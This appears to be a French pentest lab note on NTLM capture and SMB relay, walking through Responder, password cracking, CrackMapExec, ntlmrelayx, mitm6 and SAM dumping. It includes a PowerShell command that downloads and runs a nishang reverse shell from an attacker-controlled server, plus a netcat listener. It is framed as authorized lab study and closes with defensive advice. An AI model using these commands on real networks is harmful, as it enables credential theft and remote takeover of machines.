---
description: Capture et relais NTLM via SMB en environnement Windows de lab.
hidden: true
icon: network-wired
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Relais SMB en environnement Windows

{% hint style="info" %}
Le relais SMB consiste à capturer une authentification NTLM et à la relayer vers une autre machine lorsque la signature SMB n'est pas imposée. Cette note est pensée pour un lab Windows autorisé.
{% endhint %}

## Conditions à vérifier

* La signature SMB n'est pas obligatoire sur certaines machines.
* Un compte capturé possède des droits utiles sur une cible.
* Les services SMB/HTTP de Responder sont désactivés lorsque `ntlmrelayx` doit relayer.
* Les cibles sont listées dans un fichier `targets.txt`.

## Capture NTLMv2 avec Responder

```bash
python3 /usr/share/responder/Responder.py -I ens33 -w -d
```

<figure><img src="../.gitbook/assets/image (1688).png" alt=""><figcaption></figcaption></figure>

Les réseaux Windows génèrent souvent des authentifications automatiques: inventaire logiciel, tâches d'administration, accès à partages ou résolutions de noms.

<figure><img src="../.gitbook/assets/image (1691).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1692).png" alt=""><figcaption></figcaption></figure>

## Cassage hors ligne

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes
```

<figure><img src="../.gitbook/assets/image (1693).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1694).png" alt=""><figcaption></figcaption></figure>

## Énumération SMB

```bash
crackmapexec smb 192.168.71.0/24
```

<figure><img src="../.gitbook/assets/image (1676).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1687).png" alt=""><figcaption></figcaption></figure>

Valider les droits d'un compte:

```bash
crackmapexec smb 192.168.71.0/24 -u 'jordan' -p 'Password1'
```

<figure><img src="../.gitbook/assets/image (1680).png" alt=""><figcaption></figcaption></figure>

## Relais SMB avec ntlmrelayx

Désactiver SMB et HTTP dans `Responder.conf`, puis lancer Responder:

```bash
python3 /usr/share/responder/Responder.py -I ens33 -w -d
```

Lancer le relais:

```bash
ntlmrelayx.py -tf targets.txt -smb2support
```

<figure><img src="../.gitbook/assets/image (1681).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1682).png" alt=""><figcaption></figcaption></figure>

## Exécution de commande via relais

Préparer un script PowerShell:

```bash
cp /opt/nishang/Shells/Invoke-PowerShellTCP.ps1 .
mv Invoke-PowerShellTCP.ps1 PS.ps1
```

Ajouter l'appel de reverse shell à la fin du script:

```powershell
Invoke-PowerShellTcp -Reverse -IPAddress 192.168.71.128 -Port 4646
```

Servir le fichier et écouter:

```bash
python3 -m http.server 8000
rlwrap nc -nlvp 4646
```

Relayer avec une commande PowerShell:

```bash
ntlmrelayx.py -tf targets.txt -smb2support -c "powershell IEX(New-Object Net.WebClient).downloadString('http://192.168.71.143:8000/PS.ps1')"
```

<figure><img src="../.gitbook/assets/image (1684).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1686).png" alt=""><figcaption></figcaption></figure>

## Variante IPv6 avec mitm6

```bash
mitm6 -d j0rdan.local
```

<figure><img src="../.gitbook/assets/image (2082).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (2084).png" alt=""><figcaption></figcaption></figure>

Relais IPv6:

```bash
ntlmrelayx.py -6 -wh 192.168.71.128 -t smb://192.168.71.151 -socks -debug -smb2support
```

<figure><img src="../.gitbook/assets/image (2085).png" alt=""><figcaption></figcaption></figure>

Utilisation via proxy:

```bash
proxychains cme smb 192.168.71.151 -u 'JORDAN' -p 'password12345678' -d 'J0RDAN' --sam
```

## À retenir

* Le relais SMB repose surtout sur l'absence de signature SMB obligatoire.
* `Responder` et `ntlmrelayx` doivent être configurés pour ne pas se marcher dessus.
* En défense: imposer la signature SMB, réduire NTLM, surveiller LLMNR/NBNS/WPAD et limiter les droits locaux.
